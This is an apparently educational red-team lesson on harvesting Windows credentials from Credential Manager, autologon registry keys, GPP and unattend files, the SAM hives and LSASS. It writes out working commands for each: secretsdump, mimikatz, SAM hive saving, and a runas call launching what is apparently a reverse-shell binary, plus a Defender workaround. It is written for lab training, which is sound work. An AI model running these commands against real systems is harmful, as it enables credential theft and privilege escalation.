---
title: Stored Credentials and Misc Wins
status: draft
level: intermediate
time: 60 min
created: 2026-12-20
prerequisites: [06-windows-privesc/01-windows-enumeration]
tools: [cmdkey, runas, reg, mimikatz, impacket-secretsdump]
lab-safe: yes
---

# Lesson 06.04 — Stored Credentials and Misc Wins

> After this lesson you can harvest Windows credentials from Credential Manager, the registry, unattend/GPP files, and the SAM/LSASS, and reuse them to escalate.

## 1. Concept

Windows stores credentials in many places "for convenience": saved RDP/runas creds, autologon registry keys, deployment files (`unattend.xml`, Group Policy Preferences), and — once you're admin/SYSTEM — the **SAM** (local hashes) and **LSASS** (live logon secrets). Harvest them, then reuse (Pass-the-Hash, Lesson 07.04) or crack (Lesson 04.02).

Analogy: people leave spare keys under the mat, in a drawer, and taped under the desk. You check every usual hiding spot.

New terms (→ `GLOSSARY.md`): **Credential Manager**, **autologon**, **GPP cpassword**, **SAM/SYSTEM hive**, **LSASS**, **DPAPI**.

## 2. Why it matters

- **Defender's view:** disable autologon, remove GPP passwords (MS14-025), enable Credential Guard/LSA protection, don't leave unattend files. Credential hygiene is the whole game.
- **Attacker's view:** found creds often beat exploits — a stored admin password or a dumped hash escalates locally *and* laterally.

## 3. Essential commands

| Command | What it does |
|---------|--------------|
| `cmdkey /list` | List saved credentials |
| `runas /savecred /user:admin cmd` | Reuse a saved credential |
| `reg query HKLM\...\Winlogon` | Autologon DefaultUserName/Password |
| `findstr /si password *.xml *.ini *.config` | Grep files for passwords |
| `dir /s /b unattend.xml Groups.xml` | Find deployment/GPP files |
| `reg save HKLM\SAM sam; reg save HKLM\SYSTEM sys` | Dump SAM hives (as admin) |
| `impacket-secretsdump -sam sam -system sys LOCAL` | Extract local hashes offline |
| `mimikatz "sekurlsa::logonpasswords"` | Dump LSASS secrets (SYSTEM) |

## 4. Demonstration

**Saved creds → runas:**

```powershell
cmdkey /list
```

```text
Target: Domain:interactive=CORP\admin   Type: Domain Password
```

```powershell
runas /savecred /user:CORP\admin "cmd.exe /c C:\temp\rev.exe"
```

**Autologon in the registry:**

```powershell
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" | findstr /i "DefaultUserName DefaultPassword"
```

**GPP cpassword** (decryptable by design — MS14-025):

```powershell
findstr /si cpassword \\DC\SYSVOL\*.xml
# decrypt with gpp-decrypt <cpassword>
```

**Dump local hashes (once admin/SYSTEM):**

```powershell
reg save HKLM\SAM C:\temp\sam & reg save HKLM\SYSTEM C:\temp\sys
```

```bash
impacket-secretsdump -sam sam -system sys LOCAL
```

```text
Administrator:500:aad3b...:8846f7eaee8fb117ad06bdd830b7586c:::
```

That NT hash feeds Pass-the-Hash (07.04) or cracking (04.02).

What to notice: credential hunting pays off at *every* stage — low-priv (files, autologon, GPP) and post-admin (SAM/LSASS). Always grep the filesystem for `password`.

## 5. Hands-on practice

Target: *a lab Windows VM / AD lab.*

1. Run `cmdkey /list`; if creds exist, reuse with `runas /savecred`.
2. Query the Winlogon autologon keys.
3. `findstr /si password *.xml *.ini *.txt *.config` across likely dirs.
4. Once you have admin, save SAM+SYSTEM and run secretsdump offline.
5. Take one recovered hash to the PtH or cracking lesson.

## 6. Verification

- [ ] I found and reused at least one stored credential.
- [ ] I checked autologon and GPP/unattend sources.
- [ ] I dumped local hashes with secretsdump.
- [ ] I know where each recovered secret goes next (PtH/crack).

## 7. Check yourself

1. Name three places Windows stores reusable credentials.
2. What is GPP cpassword and why is it dangerous?
3. Why dump both SAM *and* SYSTEM hives?
4. What can you do with an NT hash besides crack it?

(Answers at the bottom.)

## 8. Ethics and safety note

Dumping LSASS/SAM is high-impact and heavily monitored in real environments. Lab/authorized hosts only. Never exfiltrate real credentials; redact them in writeups. See `01-docs/ETHICS-AND-LEGAL.md`.

## 9. Documentation

Save credential sources found, the dump commands, and (redacted) results to `12-labs/<box>/`. Commit:

```bash
git add -A && git commit -m "redteam: add windows-privesc 06.04 (stored creds and misc)"
```

## Troubleshooting

| Problem | Likely cause | Fix |
|---------|--------------|-----|
| `runas /savecred` prompts | No saved cred for target | Confirm `cmdkey /list` target name matches exactly |
| secretsdump "access denied" saving SAM | Not admin | Escalate first (06.02/06.03) |
| mimikatz blocked | Defender/Credential Guard | Lab AV off; use `comsvcs.dll` LSASS dump + offline parse |
| No creds anywhere | Clean box | Pivot to token/service/kernel paths |

## Further reading

- HackTricks "Windows credentials"; impacket secretsdump docs; mimikatz wiki; MS14-025 (GPP).

## Answers

1. Credential Manager (`cmdkey`), Winlogon autologon registry, GPP/unattend files, SAM, LSASS — any three.
2. An AES-encrypted password in Group Policy Preferences whose key Microsoft published, so it's trivially decryptable.
3. The SAM holds the encrypted hashes; the SYSTEM hive holds the boot key needed to decrypt them.
4. Reuse it directly via Pass-the-Hash to authenticate without ever knowing the plaintext.
